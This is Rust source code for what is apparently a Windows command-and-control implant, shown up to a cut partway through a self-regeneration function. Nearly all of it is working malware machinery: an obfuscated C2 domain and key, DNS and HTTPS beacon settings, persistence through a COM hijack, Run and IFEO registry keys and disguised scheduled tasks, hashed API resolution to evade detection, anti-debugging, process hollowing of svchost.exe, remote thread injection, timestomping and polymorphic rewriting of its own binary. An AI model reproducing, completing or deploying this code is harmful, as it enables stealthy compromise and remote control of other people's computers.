#![allow(dead_code, non_snake_case)]

use std::fs::{self, OpenOptions};
use std::io::{Read, Seek, SeekFrom, Write};
use std::net::{TcpStream, UdpSocket};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering}; // [FIX 3]
use std::sync::OnceLock;
use std::time::Duration;
use std::{env, thread};

use chacha20poly1305::aead::{Aead, Payload};
use chacha20poly1305::{KeyInit, XChaCha20Poly1305, XNonce};
use hkdf::Hkdf;
use sha2::Sha256;

#[cfg(windows)]
use std::os::raw::c_void;
#[cfg(windows)]
use std::os::windows::process::CommandExt;

// ───────────────────────────────────────────────────────────────── config ──

const OBF: &[u8] = b"obf-key-change-me";

const PSK_PLAIN: &[u8] = b"REPLACE-WITH-32-RANDOM-BYTES-PSK!!";
const PSK_LEN: usize = PSK_PLAIN.len();
const PSK_ENC: [u8; PSK_LEN] = rc4_const::<PSK_LEN>(PSK_PLAIN, OBF);

const ZONE_PLAIN: &[u8] = b"c2.yourdomain.com";
const ZONE_LEN: usize = ZONE_PLAIN.len();
const ZONE_ENC: [u8; ZONE_LEN] = rc4_const::<ZONE_LEN>(ZONE_PLAIN, OBF);

const VER: u8 = 1;
const PORT: u16 = 443;
const MARKER: &str = "--bcn";
const MAX_BODY: usize = 512 * 1024; // [FIX 2] was 256K, below the report frame budget
const CHUNK: usize = 96 * 1024;     // [FIX 2] 192K on the wire, fits max_body
const DNS_CHUNK: usize = 30;        // [FIX 7] 60-char labels, inside the 63-octet limit
const DNS_POLL: &str = "p";         // [FIX 7] non-hex label: drain the next reply slice
const DNS_POLL_MAX: usize = 1024;   // [FIX 7] 1024 x 1000 chars covers MAX_BODY
const DNS_NAME_MAX: usize = 250;
const DROP_NAMES: [&str; 4] = ["svchost_helper", "netcfg", "diagtrack", "sysidle"];
const UA: &str = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 \
                  (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";

#[cfg(all(windows, target_arch = "x86_64"))]
const HOLLOW_DEFAULT: &str = r"C:\Windows\System32\svchost.exe";
#[cfg(all(windows, target_arch = "x86"))]
const HOLLOW_DEFAULT: &str = r"C:\Windows\SysWOW64\svchost.exe";
#[cfg(not(windows))]
const HOLLOW_DEFAULT: &str = "svchost.exe";

const COM_CLSID: &str = r"HKCU\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}\InprocServer32";
const RUN_KEY: &str = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run";
const IFEO_KEY: &str = r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\fsquirt.exe";
const TASK_USER: &str = r"\Microsoft\Windows\AppID\PolicyConverter2";
const TASK_SYS: &str = r"\Microsoft\Windows\Backup\ConfigNotification";

#[cfg(windows)]
const CREATE_NO_WINDOW: u32 = 0x0800_0000;

// [FIX 1] CFG slot. Offsets are dictated by bcn_server.py CFG_FIELDS:
//   +8 flag(1) +10 port(2) +12 marker(16) +28 drops(4*8) +60 sleep(4)
//   +64 ua(96) +160 build id(12)
const MAGIC_CFG: [u8; 8] = *b"BNCFG001";
const CFG_SLOT_LEN: usize = 192; // [FIX 6] was 128; widened for a real UA string
const CFG_PORT: usize = 10;
const CFG_MARKER: usize = 12;
const CFG_DROPS: usize = 28;
const CFG_DROP_W: usize = 8;
const CFG_SLEEP: usize = 60;     // [FIX 6] was 92
const CFG_UA: usize = 64;        // [FIX 6] was 60
const CFG_UA_W: usize = 96;      // [FIX 6] was 32

#[used]
#[link_section = ".bnc"]
static mut CFG_SLOT: [u8; CFG_SLOT_LEN] = {
    let mut a = [0u8; CFG_SLOT_LEN];
    let mut i = 0usize;
    while i < 8 {
        a[i] = MAGIC_CFG[i];
        i += 1;
    }
    a
};

struct Cfg {
    port: u16,
    marker: String,
    ua: String,
    sleep: u64,
    drops: Vec<String>,
}

static CFG: OnceLock<Cfg> = OnceLock::new();

fn nul(s: &[u8]) -> String {
    let end = s.iter().position(|&b| b == 0).unwrap_or(s.len());
    String::from_utf8_lossy(&s[..end]).into_owned()
}

fn load_cfg() {
    let c = unsafe { CFG_SLOT };
    if c[..8] != MAGIC_CFG || c[8] != 1 {
        return;
    }
    let port = u16::from_le_bytes([c[CFG_PORT], c[CFG_PORT + 1]]);
    let drops: Vec<String> = c[CFG_DROPS..CFG_DROPS + 4 * CFG_DROP_W]
        .chunks(CFG_DROP_W)
        .map(nul)
        .filter(|d| !d.is_empty())
        .collect();
    let marker = nul(&c[CFG_MARKER..CFG_MARKER + 16]);
    let ua = nul(&c[CFG_UA..CFG_UA + CFG_UA_W]); // [FIX 6]
    CFG.set(Cfg {
        port: if port == 0 { PORT } else { port },
        marker: if marker.is_empty() { MARKER.to_string() } else { marker },
        ua: if ua.is_empty() { UA.to_string() } else { ua },
        sleep: u32::from_le_bytes([ // [FIX 6] sleep moved to 60
            c[CFG_SLEEP],
            c[CFG_SLEEP + 1],
            c[CFG_SLEEP + 2],
            c[CFG_SLEEP + 3],
        ]) as u64,
        drops: if drops.is_empty() {
            DROP_NAMES.iter().map(|s| s.to_string()).collect()
        } else {
            drops
        },
    })
    .ok();
}

fn cfg() -> &'static Cfg {
    CFG.get_or_init(|| Cfg {
        port: PORT,
        marker: MARKER.to_string(),
        ua: UA.to_string(),
        sleep: 0,
        drops: DROP_NAMES.iter().map(|s| s.to_string()).collect(),
    })
}

// [FIX 3] module path override, so dll mode stops reporting the host exe
static MOD_PATH: OnceLock<PathBuf> = OnceLock::new();
static HINST: AtomicUsize = AtomicUsize::new(0);

// [FIX 8] one loop per process, whichever entry path arrives first
static STARTED: AtomicBool = AtomicBool::new(false);

pub fn set_hinstance(h: *mut c_void) {
    HINST.store(h as usize, Ordering::SeqCst);
}

// ────────────────────────────────────────────────────────── obfuscation ──

const fn rc4_const<const N: usize>(data: &[u8], key: &[u8]) -> [u8; N] {
    let mut s = [0u8; 256];
    let mut i = 0usize;
    while i < 256 {
        s[i] = i as u8;
        i += 1;
    }
    let mut j = 0usize;
    let mut i = 0usize;
    while i < 256 {
        j = (j + s[i] as usize + key[i % key.len()] as usize) & 0xff;
        let t = s[i];
        s[i] = s[j];
        s[j] = t;
        i += 1;
    }
    let mut out = [0u8; N];
    let mut i = 0usize;
    let mut j = 0usize;
    let mut n = 0usize;
    while n < N && n < data.len() {
        i = (i + 1) & 0xff;
        j = (j + s[i] as usize) & 0xff;
        let t = s[i];
        s[i] = s[j];
        s[j] = t;
        out[n] = data[n] ^ s[(s[i] as usize + s[j] as usize) & 0xff];
        n += 1;
    }
    out
}

fn rc4(data: &[u8], key: &[u8]) -> Vec<u8> {
    let mut s = [0u8; 256];
    for i in 0..256 {
        s[i] = i as u8;
    }
    let mut j = 0u8;
    for i in 0..256 {
        j = j.wrapping_add(s[i]).wrapping_add(key[i % key.len()]);
        let t = s[i];
        s[i] = s[j as usize];
        s[j as usize] = t;
    }
    let (mut i, mut j) = (0u8, 0u8);
    let mut out = Vec::with_capacity(data.len());
    for &b in data {
        i = i.wrapping_add(1);
        j = j.wrapping_add(s[i as usize]);
        let t = s[i as usize];
        s[i as usize] = s[j as usize];
        s[j as usize] = t;
        let k = s[(s[i as usize].wrapping_add(s[j as usize])) as usize];
        out.push(b ^ k);
    }
    out
}

fn rand_str(n: usize) -> String {
    const CS: &[u8] = b"abcdefghijklmnopqrstuvwxyz0123456789";
    (0..n)
        .map(|_| CS[rand::random::<usize>() % CS.len()] as char)
        .collect()
}

fn jitter(min: u64, max: u64) -> u64 {
    if max <= min {
        return min;
    }
    min + rand::random::<u64>() % (max - min + 1)
}

// ───────────────────────────────────────────────────────── api hashing ──

const fn h(name: &[u8]) -> u32 {
    let mut x: u32 = 0x811c_9dc5;
    let mut i = 0usize;
    while i < name.len() {
        let mut b = name[i];
        if b >= b'A' && b <= b'Z' {
            b += 32;
        }
        x ^= b as u32;
        x = x.wrapping_mul(0x0100_0193);
        i += 1;
    }
    x
}

#[cfg(windows)]
unsafe fn hw(p: *const u16, n: usize) -> u32 {
    let mut x: u32 = 0x811c_9dc5;
    let mut i = 0usize;
    while i < n {
        let mut b = *p.add(i) as u8;
        if b >= b'A' && b <= b'Z' {
            b += 32;
        }
        x ^= b as u32;
        x = x.wrapping_mul(0x0100_0193);
        i += 1;
    }
    x
}

#[cfg(windows)]
unsafe fn hc(p: *const u8) -> u32 {
    let mut x: u32 = 0x811c_9dc5;
    let mut i = 0usize;
    loop {
        let mut b = *p.add(i);
        if b == 0 {
            return x;
        }
        if b >= b'A' && b <= b'Z' {
            b += 32;
        }
        x ^= b as u32;
        x = x.wrapping_mul(0x0100_0193);
        i += 1;
    }
}

#[cfg(all(windows, target_arch = "x86_64"))]
const LDR_OFF: usize = 0x18;
#[cfg(all(windows, target_arch = "x86"))]
const LDR_OFF: usize = 0x0C;

#[cfg(all(windows, target_arch = "x86_64"))]
const INLOAD_OFF: usize = 0x10;
#[cfg(all(windows, target_arch = "x86"))]
const INLOAD_OFF: usize = 0x0C;

#[cfg(all(windows, target_arch = "x86_64"))]
const DLLBASE_OFF: usize = 0x30;
#[cfg(all(windows, target_arch = "x86"))]
const DLLBASE_OFF: usize = 0x18;

#[cfg(all(windows, target_arch = "x86_64"))]
const NAME_OFF: usize = 0x58;
#[cfg(all(windows, target_arch = "x86"))]
const NAME_OFF: usize = 0x30;

#[cfg(all(windows, target_arch = "x86_64"))]
const BUF_OFF: usize = 8;
#[cfg(all(windows, target_arch = "x86"))]
const BUF_OFF: usize = 4;

#[cfg(all(windows, target_arch = "x86_64"))]
const NTGLOBAL_OFF: usize = 0xBC;
#[cfg(all(windows, target_arch = "x86"))]
const NTGLOBAL_OFF: usize = 0x68;

#[cfg(all(windows, target_arch = "x86_64"))]
const PEB_IMG_OFF: usize = 0x10;
#[cfg(all(windows, target_arch = "x86"))]
const PEB_IMG_OFF: usize = 0x08;

#[cfg(all(windows, target_arch = "x86_64"))]
const PEB_PP_OFF: usize = 0x20;
#[cfg(all(windows, target_arch = "x86"))]
const PEB_PP_OFF: usize = 0x10;

#[cfg(all(windows, target_arch = "x86_64"))]
mod cx {
    pub const SIZE: usize = 1232;
    pub const FLAGS: usize = 0x30;
    pub const RIP: usize = 0xF8;
    pub const DR: [usize; 4] = [0x48, 0x50, 0x58, 0x60];
    pub const FLAGS_FULL: u32 = 0x0010_000B;
    pub const SI: usize = 104;
    pub const IMAGE_BASE: usize = 0x18;
    pub const CMD_LEN: usize = 0x70;
    pub const CMD_MAX: usize = 0x72;
    pub const CMD_BUF: usize = 0x78;
    pub const RELOC_DD: usize = 0x28;
    pub const NRVA_OFF: usize = 0x6C;
    pub const DD_OFF: usize = 0x70;
}

#[cfg(all(windows, target_arch = "x86"))]
mod cx {
    pub const SIZE: usize = 716;
    pub const FLAGS: usize = 0x00;
    pub const RIP: usize = 0xB8;
    pub const DR: [usize; 4] = [0x04, 0x08, 0x0C, 0x10];
    pub const FLAGS_FULL: u32 = 0x0001_0007;
    pub const SI: usize = 68;
    pub const IMAGE_BASE: usize = 0x1C;
    pub const CMD_LEN: usize = 0x40;
    pub const CMD_MAX: usize = 0x42;
    pub const CMD_BUF: usize = 0x44;
    pub const RELOC_DD: usize = 0x28;
    pub const NRVA_OFF: usize = 0x5C;
    pub const DD_OFF: usize = 0x60;
}

const H_KERNEL32: u32 = h(b"kernel32.dll");
const H_ADVAPI32: u32 = h(b"advapi32.dll");
const H_NTDLL: u32 = h(b"ntdll.dll");

#[cfg(all(windows, target_arch = "x86_64"))]
unsafe fn peb() -> *mut u8 {
    let p: *mut u8;
    core::arch::asm!("mov {}, gs:[0x60]", out(reg) p, options(nostack, preserves_flags));
    p
}

#[cfg(all(windows, target_arch = "x86"))]
unsafe fn peb() -> *mut u8 {
    let p: *mut u8;
    core::arch::asm!("mov {}, fs:[0x30]", out(reg) p, options(nostack, preserves_flags));
    p
}

#[cfg(windows)]
unsafe fn module(want: u32) -> Option<*mut u8> {
    let peb = peb();
    if peb.is_null() {
        return None;
    }
    let ldr = *(peb.add(LDR_OFF) as *const *mut u8);
    if ldr.is_null() {
        return None;
    }
    let head = ldr.add(INLOAD_OFF) as *mut usize;
    let mut cur = *head;
    let mut guard = 0usize;
    while cur != head as usize && guard < 512 {
        let e = cur as *mut u8;
        let us = e.add(NAME_OFF);
        let len = *(us as *const u16) as usize / 2;
        let buf = *(us.add(BUF_OFF) as *const *const u16);
        if !buf.is_null() && len > 0 && hw(buf, len) == want {
            let base = *(e.add(DLLBASE_OFF) as *const *mut u8);
            if !base.is_null() {
                return Some(base);
            }
        }
        cur = *(e as *mut usize);
        guard += 1;
    }
    None
}

#[cfg(windows)]
unsafe fn export(base: *mut u8, want: u32) -> Option<*mut u8> {
    if *(base as *const u16) != 0x5A4D {
        return None;
    }
    let nt = base.add(*(base.add(0x3C) as *const u32) as usize);
    if *(nt as *const u32) != 0x0000_4550 {
        return None;
    }
    let opt = nt.add(0x18);
    let magic = *(opt as *const u16);
    let dd = opt.add(if magic == 0x20B { 0x70 } else { 0x60 });
    let rva = *(dd as *const u32) as usize;
    if rva == 0 {
        return None;
    }
    let dir = base.add(rva);
    let n_names = *(dir.add(0x18) as *const u32) as usize;
    if n_names == 0 || n_names > 65535 {
        return None;
    }
    let names = base.add(*(dir.add(0x20) as *const u32) as usize);
    let ords = base.add(*(dir.add(0x24) as *const u32) as usize);
    let funcs = base.add(*(dir.add(0x1C) as *const u32) as usize);
    for i in 0..n_names {
        let np = *(names.add(i * 4) as *const *const u8);
        if np.is_null() || hc(np) != want {
            continue;
        }
        let ord = *(ords.add(i * 2) as *const u16) as usize;
        let f = *(funcs.add(ord * 4) as *const u32) as usize;
        if f == 0 {
            return None;
        }
        return Some(base.add(f));
    }
    None
}

#[cfg(windows)]
unsafe fn r(modh: u32, name: &[u8]) -> Option<*mut u8> {
    export(module(modh)?, h(name))
}

macro_rules! api_table {
    ($($field:ident : $ty:ty => $modh:expr, $name:expr;)*) => {
        struct Api {
            $($field: Option<$ty>,)*
        }
        unsafe fn build_api() -> Api {
            Api { $($field: r($modh, $name).map(|p| std::mem::transmute(p)),)* }
        }
    };
}

#[cfg(windows)]
api_table! {
    GetProcAddress: unsafe extern "system" fn(*mut c_void, *const u8) -> *mut u8 => H_KERNEL32, b"GetProcAddress";
    LoadLibraryA: unsafe extern "system" fn(*const u8) -> *mut c_void => H_KERNEL32, b"LoadLibraryA";
    GetModuleHandleA: unsafe extern "system" fn(*const u8) -> *mut c_void => H_KERNEL32, b"GetModuleHandleA";
    GetModuleFileNameW: unsafe extern "system" fn(*mut c_void, *mut u16, u32) -> u32 => H_KERNEL32, b"GetModuleFileNameW"; // [FIX 3]
    GetCurrentProcess: unsafe extern "system" fn() -> *mut c_void => H_KERNEL32, b"GetCurrentProcess";
    GetCurrentThread: unsafe extern "system" fn() -> *mut c_void => H_KERNEL32, b"GetCurrentThread";
    IsDebuggerPresent: unsafe extern "system" fn() -> i32 => H_KERNEL32, b"IsDebuggerPresent";
    CheckRemoteDebuggerPresent: unsafe extern "system" fn(*mut c_void, *mut i32) -> i32 => H_KERNEL32, b"CheckRemoteDebuggerPresent";
    GetTickCount64: unsafe extern "system" fn() -> u64 => H_KERNEL32, b"GetTickCount64";
    GlobalMemoryStatusEx: unsafe extern "system" fn(*mut win::MemStatus) -> i32 => H_KERNEL32, b"GlobalMemoryStatusEx";
    GetDiskFreeSpaceExW: unsafe extern "system" fn(*const u16, *mut u64, *mut u64, *mut u64) -> i32 => H_KERNEL32, b"GetDiskFreeSpaceExW";
    VirtualProtect: unsafe extern "system" fn(*mut c_void, usize, u32, *mut u32) -> i32 => H_KERNEL32, b"VirtualProtect";
    CreateFileW: unsafe extern "system" fn(*const u16, u32, u32, *mut c_void, u32, u32, *mut c_void) -> *mut c_void => H_KERNEL32, b"CreateFileW";
    SetFileTime: unsafe extern "system" fn(*mut c_void, *const win::FileTime, *const win::FileTime, *const win::FileTime) -> i32 => H_KERNEL32, b"SetFileTime";
    MoveFileExW: unsafe extern "system" fn(*const u16, *const u16, u32) -> i32 => H_KERNEL32, b"MoveFileExW";
    CloseHandle: unsafe extern "system" fn(*mut c_void) -> i32 => H_KERNEL32, b"CloseHandle";
    OpenProcess: unsafe extern "system" fn(u32, i32, u32) -> *mut c_void => H_KERNEL32, b"OpenProcess";
    CreateToolhelp32Snapshot: unsafe extern "system" fn(u32, u32) -> *mut c_void => H_KERNEL32, b"CreateToolhelp32Snapshot";
    Process32FirstW: unsafe extern "system" fn(*mut c_void, *mut c_void) -> i32 => H_KERNEL32, b"Process32FirstW";
    Process32NextW: unsafe extern "system" fn(*mut c_void, *mut c_void) -> i32 => H_KERNEL32, b"Process32NextW";
    CreateProcessW: unsafe extern "system" fn(*const u16, *mut u16, *mut c_void, *mut c_void, i32, u32, *mut c_void, *const u16, *mut c_void, *mut win::ProcInfo) -> i32 => H_KERNEL32, b"CreateProcessW";
    GetThreadContext: unsafe extern "system" fn(*mut c_void, *mut u8) -> i32 => H_KERNEL32, b"GetThreadContext";
    SetThreadContext: unsafe extern "system" fn(*mut c_void, *const u8) -> i32 => H_KERNEL32, b"SetThreadContext";
    ResumeThread: unsafe extern "system" fn(*mut c_void) -> u32 => H_KERNEL32, b"ResumeThread";
    ReadProcessMemory: unsafe extern "system" fn(*mut c_void, *const c_void, *mut c_void, usize, *mut usize) -> i32 => H_KERNEL32, b"ReadProcessMemory";
    WriteProcessMemory: unsafe extern "system" fn(*mut c_void, *mut c_void, *const c_void, usize, *mut usize) -> i32 => H_KERNEL32, b"WriteProcessMemory";
    VirtualAllocEx: unsafe extern "system" fn(*mut c_void, *mut c_void, usize, u32, u32) -> *mut c_void => H_KERNEL32, b"VirtualAllocEx";
    VirtualProtectEx: unsafe extern "system" fn(*mut c_void, *mut c_void, usize, u32, *mut u32) -> i32 => H_KERNEL32, b"VirtualProtectEx";
    CreateRemoteThread: unsafe extern "system" fn(*mut c_void, *mut c_void, usize, *mut c_void, *mut c_void, u32, *mut u32) -> *mut c_void => H_KERNEL32, b"CreateRemoteThread";
    OpenProcessToken: unsafe extern "system" fn(*mut c_void, u32, *mut *mut c_void) -> i32 => H_ADVAPI32, b"OpenProcessToken";
    GetTokenInformation: unsafe extern "system" fn(*mut c_void, u32, *mut c_void, u32, *mut u32) -> i32 => H_ADVAPI32, b"GetTokenInformation";
    NtQueryInformationProcess: unsafe extern "system" fn(*mut c_void, u32, *mut c_void, u32, *mut u32) -> i32 => H_NTDLL, b"NtQueryInformationProcess";
    NtUnmapViewOfSection: unsafe extern "system" fn(*mut c_void, *mut c_void) -> i32 => H_NTDLL, b"NtUnmapViewOfSection";
}

#[cfg(windows)]
static API: OnceLock<Api> = OnceLock::new();

#[cfg(windows)]
fn api() -> Option<&'static Api> {
    API.get()
}

#[cfg(windows)]
fn init_api() {
    API.get_or_init(|| unsafe { build_api() });
}

#[cfg(windows)]
mod win {
    use super::*;

    #[repr(C)]
    pub struct FileTime {
        pub lo: u32,
        pub hi: u32,
    }

    #[repr(C)]
    pub struct MemStatus {
        pub len: u32,
        pub load: u32,
        pub total: u64,
        pub avail: u64,
        pub total_page: u64,
        pub avail_page: u64,
        pub total_virt: u64,
        pub avail_virt: u64,
        pub avail_ext: u64,
    }

    #[repr(C)]
    pub struct ProcInfo {
        pub process: *mut c_void,
        pub thread: *mut c_void,
        pub pid: u32,
        pub tid: u32,
    }

    macro_rules! call {
        ($f:ident, ($($arg:expr),*)) => {
            match super::api().and_then(|a| a.$f) {
                Some(f) => unsafe { f($($arg),*) },
                None => Default::default(),
            }
        };
    }

    pub fn IsDebuggerPresent() -> i32 { call!(IsDebuggerPresent, ()) }
    pub fn GetTickCount64() -> u64 { call!(GetTickCount64, ()) }
    pub fn GetCurrentProcess() -> *mut c_void { call!(GetCurrentProcess, ()) }
    pub fn GetCurrentThread() -> *mut c_void { call!(GetCurrentThread, ()) }
    pub fn CloseHandle(h: *mut c_void) -> i32 { call!(CloseHandle, (h)) }
    pub fn GlobalMemoryStatusEx(m: *mut MemStatus) -> i32 { call!(GlobalMemoryStatusEx, (m)) }
    pub fn GetDiskFreeSpaceExW(d: *const u16, f: *mut u64, t: *mut u64, tf: *mut u64) -> i32 {
        call!(GetDiskFreeSpaceExW, (d, f, t, tf))
    }
    pub fn GetModuleHandleA(n: *const u8) -> *mut c_void { call!(GetModuleHandleA, (n)) }
    pub fn GetModuleFileNameW(h: *mut c_void, b: *mut u16, n: u32) -> u32 {
        call!(GetModuleFileNameW, (h, b, n))
    }
    pub fn LoadLibraryA(n: *const u8) -> *mut c_void { call!(LoadLibraryA, (n)) }
    pub fn GetProcAddress(m: *mut c_void, n: *const u8) -> *mut u8 { call!(GetProcAddress, (m, n)) }
    pub fn VirtualProtect(a: *mut c_void, s: usize, n: u32, o: *mut u32) -> i32 {
        call!(VirtualProtect, (a, s, n, o))
    }
    pub fn VirtualProtectEx(h: *mut c_void, a: *mut c_void, s: usize, n: u32, o: *mut u32) -> i32 {
        call!(VirtualProtectEx, (h, a, s, n, o))
    }
    pub fn CreateFileW(n: *const u16, a: u32, sh: u32, sa: *mut c_void, d: u32, f: u32, t: *mut c_void) -> *mut c_void {
        call!(CreateFileW, (n, a, sh, sa, d, f, t))
    }
    pub fn SetFileTime(h: *mut c_void, c: *const FileTime, a: *const FileTime, w: *const FileTime) -> i32 {
        call!(SetFileTime, (h, c, a, w))
    }
    pub fn MoveFileExW(n: *const u16, m: *const u16, f: u32) -> i32 { call!(MoveFileExW, (n, m, f)) }
    pub fn OpenProcess(a: u32, i: i32, p: u32) -> *mut c_void { call!(OpenProcess, (a, i, p)) }
    pub fn OpenProcessToken(p: *mut c_void, a: u32, t: *mut *mut c_void) -> i32 {
        call!(OpenProcessToken, (p, a, t))
    }
    pub fn GetTokenInformation(t: *mut c_void, c: u32, b: *mut c_void, l: u32, r: *mut u32) -> i32 {
        call!(GetTokenInformation, (t, c, b, l, r))
    }
    pub fn CreateToolhelp32Snapshot(f: u32, p: u32) -> *mut c_void {
        call!(CreateToolhelp32Snapshot, (f, p))
    }
    pub fn Process32FirstW(h: *mut c_void, e: *mut c_void) -> i32 { call!(Process32FirstW, (h, e)) }
    pub fn Process32NextW(h: *mut c_void, e: *mut c_void) -> i32 { call!(Process32NextW, (h, e)) }
    pub fn VirtualAllocEx(h: *mut c_void, a: *mut c_void, s: usize, t: u32, p: u32) -> *mut c_void {
        call!(VirtualAllocEx, (h, a, s, t, p))
    }
    pub fn WriteProcessMemory(h: *mut c_void, d: *mut c_void, s: *const c_void, n: usize, w: *mut usize) -> i32 {
        call!(WriteProcessMemory, (h, d, s, n, w))
    }
    pub fn ReadProcessMemory(h: *mut c_void, s: *const c_void, d: *mut c_void, n: usize, r: *mut usize) -> i32 {
        call!(ReadProcessMemory, (h, s, d, n, r))
    }
    pub fn CreateRemoteThread(h: *mut c_void, sa: *mut c_void, st: usize, f: *mut c_void, p: *mut c_void, fl: u32, id: *mut u32) -> *mut c_void {
        call!(CreateRemoteThread, (h, sa, st, f, p, fl, id))
    }
    pub fn CreateProcessW(a: *const u16, c: *mut u16, pa: *mut c_void, ta: *mut c_void, ih: i32, fl: u32, e: *mut c_void, d: *const u16, si: *mut c_void, pi: *mut ProcInfo) -> i32 {
        call!(CreateProcessW, (a, c, pa, ta, ih, fl, e, d, si, pi))
    }
    pub fn GetThreadContext(h: *mut c_void, c: *mut u8) -> i32 { call!(GetThreadContext, (h, c)) }
    pub fn SetThreadContext(h: *mut c_void, c: *const u8) -> i32 { call!(SetThreadContext, (h, c)) }
    pub fn ResumeThread(h: *mut c_void) -> u32 { call!(ResumeThread, (h)) }
    pub fn NtQueryInformationProcess(h: *mut c_void, c: u32, b: *mut c_void, l: u32, r: *mut u32) -> i32 {
        call!(NtQueryInformationProcess, (h, c, b, l, r))
    }
    pub fn NtUnmapViewOfSection(h: *mut c_void, b: *mut c_void) -> i32 {
        call!(NtUnmapViewOfSection, (h, b))
    }
}

#[cfg(windows)]
unsafe fn proc(m: *mut c_void, name: &[u8]) -> Option<*mut u8> {
    if m.is_null() {
        return None;
    }
    let f = win::GetProcAddress(m, name.as_ptr());
    if f.is_null() { None } else { Some(f) }
}

#[cfg(all(windows, target_arch = "x86_64"))]
unsafe fn ssn(name: &[u8]) -> Option<u32> {
    let m = win::GetModuleHandleA(b"ntdll.dll\0".as_ptr());
    let f = proc(m, name)? as *const u8;
    if *f == 0x4C && *f.add(1) == 0x8B && *f.add(2) == 0xD1 && *f.add(3) == 0xB8 {
        Some(u32::from_le_bytes([*f.add(4), *f.add(5), *f.add(6), *f.add(7)]))
    } else {
        None
    }
}

#[cfg(all(windows, target_arch = "x86"))]
unsafe fn ssn(name: &[u8]) -> Option<u32> {
    let m = win::GetModuleHandleA(b"ntdll.dll\0".as_ptr());
    let f = proc(m, name)? as *const u8;
    if *f == 0xB8 {
        Some(u32::from_le_bytes([*f.add(1), *f.add(2), *f.add(3), *f.add(4)]))
    } else {
        None
    }
}

// ──────────────────────────────────────────────────────── polymorphic ──

const MAGIC_KEY: [u8; 8] = *b"BNKEY001";
const MAGIC_BLOB: [u8; 8] = *b"BNBLB001";
const KEY_LEN: usize = 32;
const SLOT: usize = 128;
const KEY_SLOT_LEN: usize = 8 + KEY_LEN + 1;

static PSK_RT: OnceLock<Vec<u8>> = OnceLock::new();
static ZONE_RT: OnceLock<String> = OnceLock::new();

const fn key_seed() -> [u8; KEY_SLOT_LEN] {
    let mut a = [0u8; KEY_SLOT_LEN];
    let mut i = 0;
    while i < 8 {
        a[i] = MAGIC_KEY[i];
        i += 1;
    }
    a
}

const fn blob_seed() -> [u8; SLOT] {
    let mut a = [0u8; SLOT];
    let mut i = 0;
    while i < 8 {
        a[i] = MAGIC_BLOB[i];
        i += 1;
    }
    a
}

#[used]
#[link_section = ".bnd"]
static mut KEY_SLOT: [u8; KEY_SLOT_LEN] = key_seed();

#[used]
#[link_section = ".bnd"]
static mut BLOB_SLOT: [u8; SLOT] = blob_seed();

fn xor_stream(k: &[u8], d: &[u8]) -> Vec<u8> {
    let (mut i, mut j) = (0usize, 0usize);
    d.iter()
        .map(|&b| {
            j = (j + k[i % k.len()] as usize + 1) & 0xff;
            i += 1;
            b ^ k[j % k.len()]
        })
        .collect()
}

fn rot_add(k: &[u8], d: &[u8]) -> Vec<u8> {
    d.iter()
        .enumerate()
        .map(|(n, &b)| b.rotate_left(3) ^ k[(n * 7 + 3) % k.len()])
        .collect()
}

fn rot_sub(k: &[u8], d: &[u8]) -> Vec<u8> {
    d.iter()
        .enumerate()
        .map(|(n, &b)| b.rotate_right(3) ^ k[(n * 7 + 3) % k.len()])
        .collect()
}

fn apply(v: u8, k: &[u8], d: &[u8]) -> Vec<u8> {
    match v % 3 {
        0 => xor_stream(k, d),
        1 => rc4(d, k),
        _ => rot_add(k, d),
    }
}

fn unapply(v: u8, k: &[u8], d: &[u8]) -> Vec<u8> {
    match v % 3 {
        0 => xor_stream(k, d),
        1 => rc4(d, k),
        _ => rot_sub(k, d),
    }
}

fn psk() -> Vec<u8> {
    PSK_RT.get_or_init(|| rc4(&PSK_ENC, OBF)).clone()
}

fn zone() -> String {
    ZONE_RT
        .get_or_init(|| String::from_utf8_lossy(&rc4(&ZONE_ENC, OBF)).into_owned())
        .clone()
}

fn find_slot(img: &[u8], magic: &[u8; 8], need: usize, check: fn(&[u8]) -> bool) -> Option<usize> {
    let mut from = 0usize;
    while from + 8 <= img.len() {
        let i = img[from..].windows(8).position(|w| w == &magic[..])?;
        let at = from + i;
        if at + need <= img.len() && check(&img[at..]) {
            return Some(at);
        }
        from = at + 1;
    }
    None
}

fn load_material() {
    let s = unsafe { BLOB_SLOT };
    let n = u16::from_le_bytes([s[9], s[10]]) as usize;
    if s[..8] != MAGIC_BLOB || n == 0 || n + 11 > SLOT {
        return;
    }
    let key = unsafe { KEY_SLOT[8..8 + KEY_LEN].to_vec() };
    let pt = unapply(s[8], &key, &s[11..11 + n]);
    let l = match pt.first() {
        Some(&l) if 1 + l as usize <= pt.len() => l as usize,
        _ => return,
    };
    PSK_RT.set(pt[1..1 + l].to_vec()).ok();
    ZONE_RT
        .set(String::from_utf8_lossy(&pt[1 + l..]).into_owned())
        .ok();
}

fn patch_header(img: &mut [u8]) {
    if img.len() < 0x40 {
        return;
    }
    let pe = u32::from_le_bytes([img[0x3C], img[0x3D], img[0x3E], img[0x3F]]) as usize;
    if pe + 92 > img.len() {
        return;
    }
    let ts = 1_600_000_000 + rand::random::<u32>() % 100_000_000;
    img[pe + 8..pe + 12].copy_from_slice(&ts.to_le_bytes());
    img[pe + 88..pe + 92].copy_from_slice(&[0, 0, 0, 0]);
}

fn regenerate() -> Option<PathBuf> {
    let mut img = fs::read(self_path()).ok()?;
    let kpos = find_slot(&img, &MAGIC_KEY, KEY_SLOT_LEN, |s| s[40] <= 2)?;
    let bpos = find_slot(&img, &MAGIC_BLOB, SLOT, |s| {
        u16::from_le_bytes([s[9], s[10]]) as usize <= SLOT - 11
    })?;

    let mut key = [0u8; KEY_LEN];
    for c in key.chunks_mut(8) {
        c.copy_from_slice(&rand::random::<u64>().to_le_bytes());
    }
    let v = rand::random::<u8>() % 3;

    let (p, z) = (psk(), zone());
    let mut pt = Vec::with_capacity(p.len() + z.len() + 1);
    pt.push(p.len() as u8);
    pt.extend_from_slice(&p);
    pt.extend_from_slice(z.as_bytes());
    let ct = apply(v, &key, &pt);
    if ct.len() + 11 > SLOT {
        return None;
    }

    img[kpos + 8..kpos + 8 + KEY_LEN].copy_from_slice(&key);
    img[kpos + 8 + KEY_LEN] = v;
    img[bpos + 8] = v;
